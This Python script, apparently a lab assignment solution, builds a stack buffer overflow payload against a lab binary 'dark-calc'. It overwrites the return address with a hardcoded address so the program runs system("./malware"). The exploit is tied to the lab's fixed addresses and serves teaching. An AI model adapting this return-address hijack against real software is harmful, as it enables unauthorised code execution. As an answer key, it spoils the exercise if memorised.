#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc.

思路：利用 input() 中 gets() 的无边界写入覆写 input() 的返回地址，
使 input() 返回后直接落进 eval() 内部"已经准备好 system() 实参"的指令现场，
由 dark-calc 进程亲自 system("./malware")，从而通过 malware 的父进程链检查。

input() 的栈帧（rbp = 0x721000800fe0，由固定的实验栈决定）：

    [rbp-0x10, rbp-0x01]  expression[16]      <- gets() 从这里开始往高地址写
    [rbp+0x00, rbp+0x07]  Saved RBP
    [rbp+0x08, rbp+0x0f]  Return Address      <- 改成 0x401a57

0x401a57 是 eval+0x80 的 `mov esi, 0x6030d0`，它之后的指令依次装载
printf/system 的参数并调用 system(command_buf)；跳过它前面的
memmove/memcpy 包装流程，command_buf 才会保持 input() 用 strcpy 拷进去的原样。
"""
import sys

RET_ADDR = 0x401A57          # eval+0x80: mov esi, 0x6030d0  （call 现场，rsp 需 16 字节对齐）
CMD = b"./malware #"          # '#' 之后的填充字节会被 shell 当成注释

payload = CMD + b"A" * (16 - len(CMD))   # 刚好填满 expression[16]，不含 0x0a
payload += b"B" * 8                       # 覆盖 Saved RBP
payload += RET_ADDR.to_bytes(8, "little")  # 覆盖 Return Address

assert len(payload) == 32
assert b"\n" not in payload

sys.stdout.buffer.write(payload)
